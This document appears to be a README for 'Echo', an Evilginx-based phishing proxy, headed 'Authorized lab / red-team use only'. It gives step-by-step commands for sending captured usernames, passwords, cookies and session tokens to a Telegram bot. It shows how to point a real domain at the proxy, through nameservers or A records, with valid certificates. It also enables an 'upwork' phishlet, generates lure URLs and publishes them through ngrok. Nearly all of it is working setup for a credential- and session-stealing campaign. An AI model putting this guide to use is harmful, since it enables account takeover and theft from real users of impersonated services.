# Real domain + Telegram (Echo)

Authorized lab / red-team use only.

---

## A) Telegram (alerts + control)

### 1. Create bot
1. Open Telegram → **@BotFather**
2. `/newbot` → copy **token** (`123456:ABC...`)
3. Send any message to your new bot
4. Open in browser:  
   `https://api.telegram.org/bot<TOKEN>/getUpdates`  
5. Copy **chat** → **id** (e.g. `123456789` or `-100...` for groups)

### 2. In Echo
```text
telegram setup
```
Or:
```text
telegram token 123456:ABC...
telegram chat 123456789
telegram control on
telegram on
telegram test
```

### 3. What you get
| Event | Telegram |
|--------|----------|
| Username + password captured | alert |
| All cookies/tokens captured | alert |
| `/status` | domain, IP, phishlets |
| `/sessions` | recent captures |
| `/session 3` | one session detail |
| `/phishlets` | list |
| `/lures` | lure URLs |
| `/help` | command list |

Config file: `%USERPROFILE%\.evilginx\telegram.json`

If Telegram times out (blocked network): VPN or set `HTTPS_PROXY`, optional `TELEGRAM_API_BASE`.

---

## B) Real domain — do you need nameservers?

**Two common ways:**

### Option 1 — Nameservers → your Echo server (classic Evilginx)

Use when Echo’s **built-in DNS** answers for the whole domain.

1. VPS/public IP with ports **53/udp**, **80**, **443** open  
2. At your registrar, set **NS** for the domain to:
   - `ns1.yourdomain.com`
   - `ns2.yourdomain.com`  
   (and glue A records for ns1/ns2 → your server IP — registrar panel)
3. In Echo (**not** developer mode for real certs):
```text
config domain yourdomain.com
config ipv4 external YOUR.PUBLIC.IP
config ipv4 bind 0.0.0.0
config autocert on
phishlets hostname upwork login.yourdomain.com
phishlets enable upwork
lures create upwork
lures get-url 0
```
4. Start with **public** mode:
```powershell
.\start-echo.ps1 -Public
```

Let’s Encrypt needs the hostname to resolve publicly to your IP (via that DNS).

### Option 2 — Only A records (no full NS change)

Use when you **don’t** want to move the whole domain’s nameservers.

1. Keep existing DNS (Cloudflare, etc.)
2. Create **A records** for every phish host, e.g.:
   - `login.yourdomain.com` → your IP  
   - `www.login.yourdomain.com` → your IP  
   - (and any others from `phishlets get-hosts ...`)
3. Same Echo `config domain` / hostname / enable as above  
4. Ports **80 + 443** open (80 needed for HTTP-01 / autocert flows)

You may **not** need Evilginx as the public NS if every needed hostname has an A record.

### Local vs real domain

| Mode | Start | Domain |
|------|--------|--------|
| Local lab | `.\start-echo.ps1` (developer) | `localhost` + hosts file |
| Internet | `.\start-echo.ps1 -Public` | real domain + public IP |

### Checklist (real domain)
- [ ] Public IP (home port-forward or VPS)  
- [ ] 80/443 open (and 53 if using NS mode)  
- [ ] DNS points to that IP (NS **or** A records)  
- [ ] `config domain` + `ipv4 external` = public IP  
- [ ] **Not** developer mode for real LE certs  
- [ ] Stop Apache/XAMPP on the same ports  

---

## C) Ngrok (public URL without buying a domain)

### Limits (important)
- Free ngrok = **one** public hostname (e.g. `https://abc.ngrok-free.app`).
- Evilginx phishlets that need `www.*` + more subdomains often **break** on free ngrok.
- Ngrok’s cert is valid for the **ngrok host** (good SSL in the browser).
- Best for a **quick public demo**, not full multi-host AiTM.

### Commands in Echo
```text
ngrok token <authtoken>     # from https://dashboard.ngrok.com
ngrok start                 # tunnel → https://127.0.0.1:443
ngrok detect                # read agent API :4040, save URL
ngrok apply upwork          # set domain + hostname + enable + lure URLs
ngrok                       # status
ngrok web                   # open http://127.0.0.1:4040
```

### Flow
1. Echo running in **developer** mode, Apache stopped.  
2. `ngrok token ...` then `ngrok start`  
3. `ngrok apply <phishlet>`  
4. Open the **public lure** URL printed (ngrok host + path).  

Config: `%USERPROFILE%\.evilginx\ngrok.json`

---

## Quick path for you now

1. Keep local working setup.  
2. Wire Telegram: `telegram setup` → `telegram test`.  
3. Optional public lab: `ngrok token` → `ngrok start` → `ngrok apply <phishlet>`.  
4. Serious internet: real domain → A records or NS → VPS → `-Public`.
